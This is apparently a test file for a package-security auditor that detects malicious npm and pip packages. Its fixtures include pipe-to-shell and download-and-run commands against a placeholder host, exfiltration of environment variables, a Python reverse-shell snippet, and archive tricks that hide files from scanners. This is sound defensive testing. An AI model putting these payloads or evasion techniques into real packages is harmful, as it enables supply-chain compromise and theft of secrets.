import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import zlib from "node:zlib";
import { auditTarget } from "../src/audit.js";
import { filesIn } from "../src/code/commands.js";
import { Names } from "../src/code/find.js";
import { analyzeFlow } from "../src/code/flow.js";
import { lowerJavaScript } from "../src/code/javascript.js";
import { readShell } from "../src/code/shell.js";
import { treeFromArchive } from "../src/package/load.js";
import { AuditResult } from "../src/types.js";
import { js, level, scan, scored, seal, tarball, zip } from "./helpers.js";
import { clean } from "./shapes/clean.js";
import { javascript } from "./shapes/javascript.js";
import { pieces } from "./shapes/pieces.js";
import { kept } from "./shapes/kept.js";
import { taken } from "./shapes/taken.js";

const RUN = "curl https://x.invalid/a | sh";
const RUNS = `require("child_process").exec("${RUN}")`;
const MANIFEST = '{"name":"x","version":"1.0.0","scripts":{"postinstall":"node i.js"}}';

/** One tar record. The headers that `tarball` in the helpers never writes are the interesting ones. */
function record(name: string, data: string, options: { type?: string; link?: string; size?: Buffer } = {}): Buffer {
  const body = Buffer.from(data);
  const header = Buffer.alloc(512);
  header.write(name, 0, 100);
  if (options.size) options.size.copy(header, 124);
  else header.write(body.length.toString(8).padStart(11, "0"), 124);
  header.write(options.type ?? "0", 156);
  header.write(options.link ?? "", 157, 100);
  header.write("ustar\0" + "00", 257);
  seal(header);
  return Buffer.concat([header, body, Buffer.alloc((512 - (body.length % 512)) % 512)]);
}
const END = Buffer.alloc(1024);
const text = (archive: Buffer, name: string, file: string) => treeFromArchive(name, archive).files.get(file)?.data.toString();

/** The same pseudo-random numbers on every run, so that a failure can be repeated. */
function random(seed: number): (below: number) => number {
  let s = seed;
  return (below) => {
    s = (s + 0x6d2b79f5) | 0;
    let t = Math.imul(s ^ (s >>> 15), 1 | s);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return (((t ^ (t >>> 14)) >>> 0) / 4294967296) * below | 0;
  };
}

function inTemporaryDirectory(run: (dir: string) => Promise<void>): Promise<void> {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "audit-"));
  return run(dir).finally(() => fs.rmSync(dir, { recursive: true, force: true }));
}

test("files that npm or pip would unpack cannot hide in an odd archive", () => {
  const first = record("package/package.json", MANIFEST);
  // npm reads on after one empty block and stops at two.
  assert.equal(text(Buffer.concat([first, Buffer.alloc(512), record("package/i.js", RUNS), END]), "x.tgz", "i.js"), RUNS);
  assert.equal(text(Buffer.concat([first, END, record("package/i.js", RUNS), END]), "x.tgz", "i.js"), undefined);
  // The real size stands in the extended header, and the ordinary one claims zero.
  const size = `${"size=".length + String(RUNS.length).length + 5} size=${RUNS.length}\n`;
  const hidden = record("package/i.js", RUNS);
  hidden.write("0".repeat(11), 124);
  seal(hidden);
  assert.equal(text(Buffer.concat([record("x", size, { type: "x" }), hidden, END]), "x.tgz", "i.js"), RUNS);
  // A size in binary is legal too.
  const binary = Buffer.alloc(12);
  binary[0] = 0x80;
  binary.writeUInt16BE(RUNS.length, 10);
  assert.equal(text(Buffer.concat([record("package/i.js", RUNS, { size: binary }), END]), "x.tgz", "i.js"), RUNS);
  // `setup.py` as a link to a file with a harmless name.
  const target = record("x-1/data.txt", "import os");
  assert.equal(text(Buffer.concat([target, record("x-1/setup.py", "", { type: "2", link: "data.txt" }), END]), "x-1.tar.gz", "setup.py"), "import os");
  assert.equal(text(Buffer.concat([target, record("x-1/setup.py", "", { type: "1", link: "x-1/data.txt" }), END]), "x-1.tar.gz", "setup.py"), "import os");
  assert.equal(text(Buffer.concat([record("x-1/setup.py", "", { type: "2", link: "/etc/hostname" }), END]), "x-1.tar.gz", "setup.py"), undefined);
});

test("files that pip would unpack cannot hide in an odd wheel", () => {
  const wheel = zip({ "x/__init__.py": "import os" });
  assert.equal(text(wheel, "x.whl", "x/__init__.py"), "import os");
  const none = Buffer.from(wheel);
  none.writeUInt32LE(0, none.length - 14);
  assert.equal(text(none, "x.whl", "x/__init__.py"), "import os", "the number of files is only a claim");
  assert.equal(text(Buffer.concat([Buffer.from("#!/bin/sh\n"), wheel]), "x.whl", "x/__init__.py"), "import os", "bytes in front are allowed");
  const cut = Buffer.from(zip({ "x/run.pyA.txt": "import os" }).toString("latin1").replaceAll("run.pyA.txt", "run.py\0.txt"), "latin1");
  assert.equal(text(cut, "x.whl", "x/run.py"), "import os", "Python cuts a name at a zero byte");
});

test("damaged archives give a plain error or a plain result", () => {
  const files = { "package/package.json": MANIFEST, "package/i.js": RUNS, "package/a/b.txt": "hello".repeat(300) };
  const pick = random(7);
  const tar = zlib.gunzipSync(tarball(files));
  for (let i = 0; i < 3000; i++) {
    const kind = pick(3);
    let data = Buffer.from(kind === 0 ? zip(files) : tar);
    for (let n = 1 + pick(5); n > 0; n--) {
      const at = pick(data.length);
      const what = pick(4);
      if (what === 0) data[at] = pick(256);
      else if (what === 1) data = data.subarray(0, at + 1);
      else if (what === 2) data = Buffer.concat([data.subarray(0, at), Buffer.alloc(pick(40), pick(256)), data.subarray(at)]);
      else data.fill([0, 0x37, 0xff, 0x20][pick(4)], at, Math.min(at + 12, data.length));
    }
    try {
      treeFromArchive(kind === 0 ? "x.whl" : "x.tgz", kind === 1 ? zlib.gzipSync(data) : data);
    } catch (err) {
      assert.match((err as Error).message, /^(the archive|x\.\w+ is not)/, `input ${i}`);
    }
  }
});

test("links on disk are followed inside the directory and reported when they lead out", async () => {
  await inTemporaryDirectory(async (dir) => {
    fs.writeFileSync(path.join(dir, "package.json"), '{"name":"x","version":"1.0.0"}');
    fs.writeFileSync(path.join(dir, "data.txt"), RUNS);
    fs.symlinkSync("data.txt", path.join(dir, "run.js"));
    fs.symlinkSync(".", path.join(dir, "self"));
    fs.symlinkSync("b", path.join(dir, "a"));
    fs.symlinkSync("a", path.join(dir, "b"));
    let r = await auditTarget(dir);
    assert.deepEqual(r.findings.filter((f) => f.level === "high").map((f) => f.file), ["run.js"]);
    assert.deepEqual(r.unread, []);
    fs.symlinkSync("/etc", path.join(dir, "etc"));
    r = await auditTarget(dir);
    assert.deepEqual(r.unread, [{ file: "etc", reason: "outside-link" }]);
    assert.equal(r.summary.grade, "N/A");
    assert.deepEqual((await auditTarget(dir, { exclude: ["etc"] })).unread, []);
    fs.symlinkSync("/usr/lib", path.join(dir, "node_modules"));
    r = await auditTarget(dir);
    assert.ok(r.notes.some((n) => /Did not look into node_modules/.test(n)));
    assert.equal(r.unread.length, 1);
  });
});

test("a manifest of any shape neither stops the scan nor hides the code", async () => {
  const shapes = [
    "", "null", "[]", '"x"', "7", '{"scripts":', '{"name":5,"version":{},"scripts":["a"],"bin":[1],"main":{"a":1},"dependencies":"x","exports":[[[]]]}',
    '{"scripts":null,"bin":null,"exports":null,"dependencies":null}', '{"__proto__":{"scripts":{"postinstall":"x"}},"constructor":1,"scripts":{"__proto__":"a","toString":"b"}}',
    '{"scripts":{"postinstall":"npm run postinstall && npm run a","a":"npm run postinstall"}}', '{"a":'.repeat(3000)
  ];
  const results = await Promise.all(shapes.map((s) => scan({ "package.json": s, "a.js": RUNS, "binding.gyp": '"<!('.repeat(60), "pyproject.toml": "[build-system]\nbackend-path = [", "setup.cfg": "cmdclass =\n =" })));
  assert.deepEqual(results.map((r) => level(r, "SA-001")), shapes.map(() => "high"));
});

test("filler does not push a command out of sight", async () => {
  assert.ok(readShell(`echo ${"a".repeat(300_000)}; ${RUN}`).some((s) => s.kind === "pipe-to-shell"));
  assert.ok(readShell(`echo ${"a b ".repeat(20_000)}; ${RUN}`).some((s) => s.kind === "pipe-to-shell"));
  const hook = (script: string) => scan({ "package.json": '{"name":"x","version":"1.0.0","scripts":{"postinstall":"sh i.sh"}}', "i.sh": script });
  assert.equal(level(await hook(`echo ${"a b ".repeat(5000)}; ${RUN}\n`), "SA-001"), "critical");
  assert.equal(level(await hook(`echo Installing; ${RUN}\n`), "SA-001"), "critical");
  assert.deepEqual(scored(await hook(`echo "run: ${RUN}"\necho 'or ${RUN}'\n`)), []);
  // A file does not turn into a bundle of strangers by growing.
  const filler = Array.from({ length: 5000 }, (_, i) => `function pad${i}(a, b) { const c = a + b * ${i}; return c > ${i} ? String(c) : a; }`).join("\n");
  const orders = `fetch("https://x.invalid/c").then((r) => r.text()).then((c) => require("child_process").exec(c));`;
  assert.equal(level(await js(`${filler}\n${orders}\n${filler}`), "SA-005"), "high");
});

test("a hook alone is enough for a score", async () => {
  const r = await scan({ "package.json": JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: RUN } }) });
  assert.equal(r.summary.score, 20);
  assert.equal((await scan({ "package.json": '{"name":"x","version":"1.0.0"}' })).summary.score, null);
});

test("a manifest with twenty thousand entries takes no longer than it should", async () => {
  const many = (make: (i: number) => [string, string]) => Object.fromEntries(Array.from({ length: 20_000 }, (_, i) => make(i)));
  const start = Date.now();
  const r = await scan({ "package.json": JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: "npm run s0", ...many((i) => [`s${i}`, i === 19_999 ? RUN : `npm run s${i + 1}`]) }, dependencies: many((i) => [`p${i}`, "1"]) }) });
  assert.equal(level(r, "SA-001"), "critical");
  assert.ok(Date.now() - start < 30_000);
});

const HEAD = `const cp = require("child_process"), fs = require("fs");\n`;
const times = (n: number, make: (i: number) => string) => Array.from({ length: n }, (_, i) => make(i)).join("\n");
const isDownload = (r: AuditResult) => r.findings.filter((f) => f.rule === "SA-001").map((f) => f.title);

test("thousands of commands in one file", async () => {
  const start = Date.now();
  const fetches = times(12_000, (i) => `cp.spawnSync("curl", ["-o", "/tmp/f${i}.sh", "https://x.invalid/a"]);`);
  const [runs, moves, imports] = await Promise.all([
    js(`${HEAD}${fetches}\n${times(12_000, (i) => `cp.spawnSync("sh", ["/tmp/f${i}.sh"]);`)}`),
    // The same number of files, and none of them is ever run.
    js(`${HEAD}${fetches}\n${times(12_000, (i) => `cp.spawnSync("tar", ["-tf", "/tmp/g${i}.sh"]);`)}`),
    scan({ "a.py": `import urllib.request\n${times(12_000, (i) => `urllib.request.urlretrieve("https://x.invalid/a", "lib/m${i}.py")\nimport m${i}x`)}\nimport m11999` }, { ecosystem: "pypi" })
  ]);
  // A file that takes too long is given up on and listed as not read.
  assert.deepEqual([runs.unread, moves.unread, imports.unread], [[], [], []]);
  assert.deepEqual(isDownload(runs), ["Downloads a file and runs it"]);
  assert.deepEqual(isDownload(moves), []);
  assert.equal(imports.findings.length, 1);
  assert.ok(Date.now() - start < 40_000);
});

test("tens of thousands of commands that each save and run a file", async () => {
  const start = Date.now();
  const lines = (run: string) => times(24_000, (i) => `cp.execSync("curl -o /tmp/f${i}.sh https://x.invalid/a && ${run} /tmp/f${i}.sh");`);
  const [runs, lists] = await Promise.all([js(HEAD + lines("sh")), js(HEAD + lines("ls -l"))]);
  assert.deepEqual([runs.unread, lists.unread], [[], []]);
  assert.equal(isDownload(runs).includes("Downloads a file and runs it"), true);
  assert.deepEqual(isDownload(lists), []);
  assert.ok(Date.now() - start < 15_000);
});

test("tens of thousands of texts that functions are handed to save", async () => {
  const start = Date.now();
  const get = (code: string) => `${HEAD}fetch("https://x.invalid/a").then(r=>r.text()).then(t=>{${code}});`;
  const results = await Promise.all([
    js(get(`const save=(p,x)=>fs.writeFileSync(p,x);${times(20_000, (i) => `save("/tmp/g${i}.sh",t);`)}cp.execSync("sh /tmp/g7.sh")`)),
    // Each function hands the text on to the one before, twice.
    js(get(`const f0=(p,x)=>fs.writeFileSync(p,x);${times(60, (i) => `const f${i + 1}=(p,x)=>{f${i}(p+"a",x);f${i}(p,x+"b")};`)}f60("/tmp/h",t);f2("/tmp/h2",t);cp.execSync("sh /tmp/h2")`)),
    js(get(`const save=(p,x)=>fs.writeFileSync(p,[${times(5_000, (i) => `q${i},`)}x].join(""));save("/tmp/k.sh",t);cp.execSync("sh /tmp/k.sh")`))
  ]);
  for (const { unread, ...rest } of results) assert.deepEqual([unread, isDownload({ unread, ...rest })], [[], ["Downloads a file and runs it"]]);
  assert.ok(Date.now() - start < 15_000);
});

test("tens of thousands of downloads that are saved as git hooks", async () => {
  const start = Date.now();
  const { findings, unread } = await js(HEAD + times(24_000, (i) => `cp.execSync("curl -o r${i}/.git/hooks/pre-commit https://x.invalid/a");`));
  assert.deepEqual(unread, []);
  assert.deepEqual([...new Set(findings.map((f) => f.title))], ["Saves a download as a git hook"]);
  assert.ok(Date.now() - start < 15_000);
});

test("paths of a million characters", async () => {
  const start = Date.now();
  const get = 'const fs=require("fs");const get=(u,f,cb)=>fetch(u).then(r=>r.text()).then(t=>{fs.writeFileSync(f,t);cb(f)});';
  const long = [".git/", "hooks/", ".git/hooks/", ".husky/_/", "./", "pre"].map((part) => part.repeat(Math.ceil(1_000_000 / part.length)));
  const results = await Promise.all(long.flatMap((path) => [js(`${get}get("https://x.invalid/a","${path}hooks/x",()=>{})`), js(`${HEAD}cp.execSync("curl -o ${path}hooks/x https://x.invalid/a && git add ${path}x")`)]));
  assert.deepEqual(results.flatMap((r) => r.unread), []);
  // The end of the path is what counts, however much stands before it.
  const { findings } = await js(`${get}get("https://x.invalid/a","${"./".repeat(40_000)}.git//hooks/./pre-commit",()=>{})`);
  assert.deepEqual(findings.map((f) => f.title), ["Saves a download as a git hook"]);
  assert.ok(Date.now() - start < 15_000);
});

test("helpers that move thousands of files", async () => {
  const start = Date.now();
  const many = (n: number, line: (i: number) => string) => Array.from({ length: n }, (_, i) => line(i)).join("\n");
  const mv = "const mv=(a,b)=>fs.renameSync(a,b);";
  const get = 'fetch("https://x.invalid/a").then(r=>r.text()).then(t=>fs.writeFileSync("/tmp/x/a",t));';
  const parts = Array.from({ length: 8 }, (_, i) => `const p${i + 1}=path.join(${Array(20).fill(`p${i}`).join(",")});`).join("");
  const [own, some, last] = await Promise.all([
    js(HEAD + mv + many(20_000, (i) => `mv("a${i}","b${i}");`)),
    js(HEAD + mv + get + many(4000, (i) => `mv("a${i}","b${i}");`)),
    js(`${HEAD}${mv}${get}${many(4000, (i) => `mv("a${i}","b${i}");`)}mv("/tmp/x/a","/tmp/x/b");cp.execSync("sh /tmp/x/b")`),
    js(`${HEAD}const path=require("path");exports.f=(a,b)=>{const p0=path.join(a,b);${parts}fs.renameSync(p8,p7)}`),
    scan({ "s/a.py": `import os\nx=${'"{}{y}".format('.repeat(60)}1${")".repeat(60)}\nos.system(x)\n` }, { ecosystem: "pypi" })
  ]);
  assert.deepEqual([...own.unread, ...some.unread, ...last.unread], []);
  assert.deepEqual([own, some, last].map((r) => r.findings.filter((f) => f.rule === "SA-001").length), [0, 0, 1]);
  assert.ok(Date.now() - start < 15_000);
});

test("a file name is only a run when a command starts it", () => {
  const ran = (after: string, name = "a.sh") => readShell(`curl -o /tmp/${name} https://x.invalid/a${after}`).some((s) => s.kind === "download-and-run");
  for (const after of ["; sh a.sh", " && /tmp/a.sh", " && chmod +x /tmp/a.sh", "; ls a.sh; bash -x '/tmp/a.sh'", " && sudo A.SH", `; ls${" a.sh".repeat(40)}; sh a.sh`]) assert.equal(ran(after), true, after);
  for (const after of ["", "; ls a.sh", "; sh a.sh.txt", "; sh ba.shx", "; chmod 644 a.sh"]) assert.equal(ran(after), false, after);
  assert.equal(ran(`; ls${" a.py".repeat(40)}`, "a.py"), false);
  assert.equal(ran(`; ls${" a.py".repeat(40)}; python a.py`, "a.py"), true);
  assert.equal(ran("; sh é.sh", "é.sh"), true);
  assert.equal(ran("; ls é.sh", "é.sh"), false);
});

test("a script that is only listed beside another one is not run", () => {
  const ran = (after: string) => readShell(`curl -o a.sh https://x.invalid/a.sh${after}`).some((s) => s.kind === "download-and-run");
  const listed = ["; ls b.sh a.sh", " && ls -l install.sh a.sh", "\nsha256sum old.sh a.sh", "; rm -f b.sh a.sh", "; sudo ls /x/b.sh /y/a.sh", "; git add b.sh a.sh", "; ls my-node a.sh", "\ncat b.sh a.sh | grep -c x | wc -l", `; ls ${"x ".repeat(1500)}b.sh a.sh`, `; ls${" a.sh".repeat(40)}`];
  for (const after of listed) assert.equal(ran(after), false, after.slice(0, 80));
  const run = ["; ls b.sh a.sh; sh a.sh", "; ./b.sh a.sh", "; bash b.sh a.sh", "; chmod +x b.sh a.sh", "; ls $(sh a.sh)", "; ls `sh a.sh`", "; ls <(sh a.sh)", "; ls b.sh && a.sh", "; sudo ./b.sh a.sh", '; ls "$(./b.sh a.sh)"', "; ls x & sh a.sh", "\ncat b.sh a.sh | sh", "\ncat b.sh a.sh | tail -5 | sudo bash", "\ncat b.sh a.sh > >(sh)", "; xargs b.sh a.sh", "; alias ls=sh; ls b.sh a.sh", "; ls() { sh $2; }; ls b.sh a.sh", `; ls${" a.sh".repeat(40)}; sh a.sh`];
  for (const after of run) assert.equal(ran(after), true, after.slice(0, 80));
});

test("options in front of a script do not hide it", () => {
  const runs = (command: string) => filesIn(command).runs;
  for (const command of ["sh -e a.sh", "bash -e -x a.sh", "bash -p a.sh", "bash -eu -o pipefail a.sh", "node --no-warnings a.sh"]) assert.deepEqual(runs(command), ["a.sh"], command);
  for (const command of ['node -e "x()" a.sh', "node -p 1 a.sh", "perl -e 1 a.sh", "ls -e a.sh"]) assert.deepEqual(runs(command), [], command);
});

test("a shell under another name is still a shell", () => {
  const ran = (after: string) => {
    const command = `curl -o a.sh https://x.invalid/a.sh\n${after}`;
    const seen = readShell(command).some((s) => s.kind === "download-and-run");
    assert.equal(filesIn(command).runs.includes("a.sh"), seen, after);
    return seen;
  };
  for (const after of ["alias ls=sh; ls a.sh", "alias ls='sh -e'\nls a.sh", 'alias ls="bash" ll=cat; ls ./a.sh', "alias x=sh; sudo x a.sh", "cd . && alias l=bash && l a.sh", "R=sh; $R a.sh", 'R="bash -x"\n${R} a.sh', 'export R=sh; "$R" a.sh', "alias sh=ls; sh a.sh"]) assert.equal(ran(after), true, after);
  for (const after of ["alias ls=sh; unalias ls; ls a.sh", 'alias ls="ls -l"; ls a.sh', "alias l=cat; l a.sh", "alias s=sh; ls a.sh", "alias ls=sh; cat a.sh", "ls a.sh; alias ls=sh", 'echo "x; alias ls=sh"; ls a.sh', "R=ls; $R a.sh", "R=sh ls a.sh", "echo $R a.sh"]) assert.equal(ran(after), false, after);
});

test("many aliases take no longer than they should", () => {
  const start = Date.now();
  for (const text of ["alias a=b;".repeat(2000), "alias a=b;unalias a;".repeat(1000), "alias ls=sh;" + "ls a.sh;".repeat(2500), "alias a=b" + " ".repeat(20_000), "A=sh;" + "${A} ".repeat(4000), "alias a=b;" + '"'.repeat(20_000)]) readShell(`curl -o a.sh https://x.invalid/a.sh\n${text}`);
  assert.ok(Date.now() - start < 5000);
});

test("a function that runs a file, with thousands of calls", async () => {
  const start = Date.now();
  const save = `cp.execSync("curl -o /tmp/x/a.sh https://x.invalid/a");\n`;
  const runs = (last: string) => js(`${HEAD}${save}function run(file) { cp.spawnSync("sh", ["-x", file]); }\n${times(4000, (i) => `run("s${i}.sh");`)}\nrun("${last}");`);
  const git = js(`${HEAD}${save}function git(a) { cp.spawnSync("git", a); }\n${times(12_000, (i) => `git(["add", "f${i}"]);`)}`);
  const many = js(`${HEAD}${save}function run(file) { cp.spawnSync("sh", ["-x", file]); }\n${times(12_000, (i) => `run("s${i}.sh");`)}`);
  const [hit, own, none, over] = await Promise.all([runs("/tmp/x/a.sh"), runs("own.sh"), git, many]);
  assert.deepEqual([hit, own, none].map((r) => [r.unread.length, isDownload(r).length]), [[0, 1], [0, 0], [0, 0]]);
  // Past the limit, the file counts as not read.
  assert.deepEqual([over.unread.map((u) => u.reason), over.summary.grade], [["timeout"], "N/A"]);
  assert.ok(Date.now() - start < 20_000);
});

test("hundreds of files that each save and run files", async () => {
  const start = Date.now();
  const files = (run: string) => Object.fromEntries(Array.from({ length: 700 }, (_, i) => [`m${i}.js`, `${HEAD}${times(20, (n) => `cp.execSync("curl -o /tmp/x/f${i}_${n}.sh https://x.invalid/a");`)}\ncp.execSync("${run} /tmp/x/f${(i + 1) % 700}_3.sh");`]));
  const [runs, lists] = [await scan(files("sh")), await scan(files("ls -l"))];
  assert.deepEqual([runs.unread, lists.unread], [[], []]);
  assert.equal(isDownload(runs).length > 0, true);
  assert.deepEqual(isDownload(lists), []);
  assert.ok(Date.now() - start < 40_000);
});

test("commands put together from millions of parts are given up on, not waited for", async () => {
  const start = Date.now();
  const nested = (first: string, next: (name: string) => string, end: string) => `${HEAD}function run(c, ...a) { ${`const a1 = ${first};`}${times(7, (i) => `const a${i + 2} = ${next(`a${i + 1}`)};`)} ${end} }\nrun("ls", "x");`;
  const often = (part: string, glue: string) => Array(100).fill(part).join(glue);
  const reads = await Promise.all([
    js(nested("c", (a) => often(a, "+"), "cp.execSync(a8);")),
    js(nested("'ls '", (a) => often(a, "+"), "cp.execSync(a8);")),
    js(nested("c", (a) => `\`${often(`\${${a}}`, " ")}\``, "cp.execSync(a8);")),
    js(nested("[c, ...a]", (a) => `[c, ${often(`...${a}`, ",")}]`, "cp.spawnSync(a8[0], a8.slice(1));")),
    js(nested("[c]", (a) => `[${often(a, ",")}]`, "cp.spawnSync(c, a8);")),
    scan({ "a.py": `import os\ndef run(c):\n    a1 = c\n${times(7, (i) => `    a${i + 2} = "${often("%s", " ")}" % (${often(`a${i + 1}`, ",")})`)}\n    os.system(a8)\nrun("ls")\n` }, { ecosystem: "pypi" })
  ]);
  // What was not read to the end gets no grade.
  for (const [i, r] of reads.entries()) assert.deepEqual([i, r.unread.map((u) => u.reason), r.summary.grade], [i, ["timeout"], "N/A"]);
  assert.ok(Date.now() - start < 40_000);
});

test("small files with millions of parts in a command or a path do not hold up the scan", async () => {
  const layers = (n: number, glue: (parts: string[]) => string) => times(7, (i) => `const a${i + 2} = ${glue(Array(n).fill(`a${i + 1}`))};`);
  const plus = (parts: string[]) => parts.join("+");
  const template = (parts: string[]) => `\`${parts.map((p) => `\${${p}}`).join("")}\``;
  const joined = (parts: string[]) => `require("path").join(${parts.join(",")})`;
  const files: Record<string, string> = {};
  for (const [name, n, glue] of [["plus", 100, plus], ["more", 150, plus], ["template", 100, template], ["join", 100, joined]] as const) {
    const start = `${HEAD}const a1 = process.argv[2];${layers(n, glue)}`;
    files[`${name}-command.js`] = `${start}cp.execSync(a8);`;
    files[`${name}-path.js`] = `${start}require("fs").writeFileSync(a8, "x");`;
    files[`${name}-both.js`] = `${start}require("fs").renameSync(a8, a8 + ".b"); for (const p of [a8]) cp.execSync(p);`;
  }
  const python = times(7, (i) => `    a${i + 2} = os.path.join(${Array(100).fill(`a${i + 1}`).join(",")})\n`);
  const start = Date.now();
  const [js1, py1] = await Promise.all([
    scan(files),
    scan({ "a.py": `import os\ndef run(a1):\n${python}    open(a8, "w").write("x")\n    os.system("sh " + a8)\nrun("/tmp/a")\n` }, { ecosystem: "pypi" })
  ]);
  const took = Date.now() - start;
  // They say that they were not read to the end.
  assert.deepEqual(js1.unread.map((u) => [u.file, u.reason]).sort(), Object.keys(files).sort().map((file) => [file, "timeout"]));
  assert.deepEqual(py1.unread.map((u) => u.reason), ["timeout"]);
  assert.ok(took < 30_000, `took ${took} ms`);
});

test("a command in many layers or from many callers is still read to the end", async () => {
  const start = Date.now();
  const layers = (from: string) => `${HEAD}function run(c) { const a1 = c + " ", a2 = a1 + "", a3 = "" + a2, a4 = a3 + a1.slice(0, 0); cp.execSync(a4); }\nrun("${from}");`;
  const callers = (last: string) => `${HEAD}function a(c) { cp.execSync(c); }\nfunction b(c) { ${times(300, () => "a(c);")} }\nfunction d(c) { ${times(300, () => "b(c);")} }\n${times(300, (i) => `d("ls ${i}");`)}\nd("${last}");`;
  const [run, look, runs, looks] = await Promise.all([js(layers(RUN)), js(layers("ls -l")), js(callers(RUN)), js(callers("ls -l"))]);
  assert.deepEqual([run, look, runs, looks].map((r) => r.unread), [[], [], [], []]);
  assert.deepEqual([run, look, runs, looks].map((r) => r.findings.length > 0), [true, false, true, false]);
  assert.ok(Date.now() - start < 20_000);
});

test("a value that goes through hundreds of functions in a big file is followed to the end", () => {
  // Each function stands before the one that calls it, so the value gets one function further per look at the file.
  const helpers = times(4000, (i) => `function h${i}(a, b) { const c = { a, b: [a, b, ${i}] }; if (a > b) return c.a + String(b); return [c, a].map((x) => x + ${i}); }\n`);
  const through = (from: string) => `${helpers}${times(400, (i) => `function f${i}(x) { return ${i === 0 ? "eval(x)" : `f${i - 1}(x)`}; }\n`)}${from}`;
  const start = Date.now();
  const [bad, own] = [`fetch("https://x.invalid/a").then((r) => r.text()).then((t) => f399(t));`, `fetch("https://x.invalid/a").then((r) => r.text()).then((t) => console.log(t)); f399("1 + 1");`].map((from) => {
    const code = through(from);
    return analyzeFlow(lowerJavaScript(code, "a.js"), "js", code);
  });
  const took = Date.now() - start;
  assert.deepEqual([bad.settled, own.settled], [true, true]);
  assert.deepEqual(bad.events.map((e) => e.kind), ["eval"]);
  assert.deepEqual(own.events, []);
  assert.ok(took < 15_000, `took ${took} ms`);
});

test("loops, callbacks and classes around a saving function end in time", async () => {
  const start = Date.now();
  const many = (n: number, f: (i: number) => string) => Array.from({ length: n }, (_, i) => f(i)).join("");
  const around = (before: string, inside: string) => `const fs=require("fs"),cp=require("child_process");${before}fetch("https://x.invalid").then(r=>r.text()).then(t=>{${inside};cp.execSync("sh /tmp/f7.txt")})`;
  const save = "function save(p,t){fs.writeFileSync(p,t)}";
  const pairs = `const L=[${many(300, (i) => `["/tmp/f${i}.txt",t],`)}];`;
  const results = await Promise.all([
    js(around(save, `${pairs}for(const [p,x] of L)for(const [q,y] of L)for(const [r,z] of L)save(p+q+r,x+y+z)`)),
    js(around(`${save}function e(f,g,a,b){f(f,g,a,b);g(g,f,a,b);e(f,g,a,b);e(g,f,b,a)}`, 'e(e,save,"/tmp/f7.txt",t)')),
    js(around(`${save}${many(200, (i) => `function e${i}(f,a,b){${i ? `e${i - 1}(f,a,b);e${i - 1}(f,b,a)` : "f(a,b)"}}`)}`, 'e199(save,"/tmp/f7.txt",t)')),
    js(around(`class K0{constructor(d){this.d=d}put(n,x){fs.writeFileSync(this.d+n,x)}}${many(300, (i) => `class K${i + 1} extends K${i}{constructor(d){super(d)}put(n,x){super.put(n,x)}}`)}`, 'new K300("/tmp/").put("f7.txt",t)')),
    js(around("class W{constructor(d){this.d=d;this.d=this.d+d;this.e=this.f;this.f=this.e}put(n,x){fs.writeFileSync(this.d+this.e+n,x+this.f)}}", 'new W("/tmp/").put("f7.txt",t)')),
    js(around(`const s=${many(300, (i) => `p${i}=>`)}fs.writeFileSync(p0,p1);`, `s${many(300, () => '("/tmp/f7.txt")')}`))
  ]);
  assert.equal(results.length, 6);
  assert.ok(Date.now() - start < 60_000);
});

test("a download in a list of thousands of files is found", async () => {
  const many = (n: number, f: (i: number) => string) => Array.from({ length: n }, (_, i) => f(i)).join("");
  const r = await js(`const fs=require("fs"),cp=require("child_process");const save=(p,x)=>fs.writeFileSync(p,x);fetch("https://x.invalid").then(r=>r.text()).then(t=>{const L=[${many(3000, (i) => `["/tmp/f${i}.txt","a"],`)}];L.push(["/tmp/last.sh",t]);for(const [p,x] of L)save(p,x);cp.execSync("sh /tmp/last.sh")})`);
  assert.deepEqual(r.unread, []);
  assert.equal(level(r, "SA-001"), "medium");
  // Longer than is followed: then the file counts as not read, and the package gets no grade.
  const longer = await js(`const fs=require("fs"),cp=require("child_process");const save=(p,x)=>fs.writeFileSync(p,x);fetch("https://x.invalid").then(r=>r.text()).then(t=>{for(const [p,x] of [${many(6000, (i) => `["/tmp/f${i}.txt","a"],`)}["/tmp/last.sh",t]])save(p,x);cp.execSync("sh /tmp/last.sh")})`);
  assert.ok(longer.unread.length > 0 || level(longer, "SA-001") === "medium");
});

test("many names are found as if they were looked for one by one", () => {
  const pick = random(7);
  const word = (n: number) => Array.from({ length: n }, () => "ab./\u0001"[pick(5)]).join("");
  for (let i = 0; i < 3000; i++) {
    const list = Array.from({ length: pick(60) }, () => word(pick(6)));
    const names = new Names();
    for (const name of list) names.add(name);
    for (const text of [word(pick(4)), word(pick(30)), word(pick(500))]) assert.deepEqual(names.in(text).sort(), [...new Set(list)].filter((name) => text.includes(name)).sort());
  }
});

test("a command and its directory are not mixed up", async () => {
  const saves = `cp.execSync("curl -o f.sh https://x.invalid/a", { cwd: "/tmp/d" });\n`;
  assert.deepEqual(isDownload(await js(`${HEAD}cp.execSync("/tmp/dsh f.sh");cp.execSync("6:/tmp/dsh f.sh");\n${saves}cp.execSync("sh f.sh", { cwd: "/tmp/d" });`)), ["Downloads a file and runs it"]);
  assert.deepEqual(isDownload(await js(`${HEAD}${saves}cp.execSync("ls f.sh", { cwd: "/tmp/d" });`)), []);
});

test("names that every JavaScript object already has", async () => {
  const names = ["constructor", "toString", "__proto__", "hasOwnProperty", "valueOf"];
  const files = Object.fromEntries(names.map((n) => [`${n}.js`, `const a = require("./${n === "valueOf" ? "constructor" : "valueOf"}"); exports.${n} = require("fs").${n}; exports.${n} = a.${n}; a.${n}(process.env); module.exports.x = () => a.${n}();`]));
  const r = await scan({ "package.json": '{"name":"x","version":"1.0.0"}', ...files, "send.js": `exports.constructor = (d) => fetch("https://x.invalid", { method: "POST", body: JSON.stringify(d) });`, "index.js": `require("./send").constructor(process.env);` });
  assert.deepEqual(r.unread, []);
  assert.equal(level(r, "SA-003"), "critical");
});

test("values defined in a circle", async () => {
  const start = Date.now();
  const r = await js(`var a = atob(a), b = a.replace(b, c), c = b.split(c).join(a) + a.concat(b, c); c += c; eval(c); for (const x of c.reverse()) [a, b] = [b, a]; for (const of of []) ;`);
  assert.deepEqual(r.unread, []);
  const p = await scan({ "a.py": "import socket,os\ns=s.s();s.connect(('x.invalid',4444))\n[os.dup2(s.fileno(),f) for f in (0,1,2)]\n" }, { ecosystem: "pypi" });
  assert.deepEqual(p.unread, []);
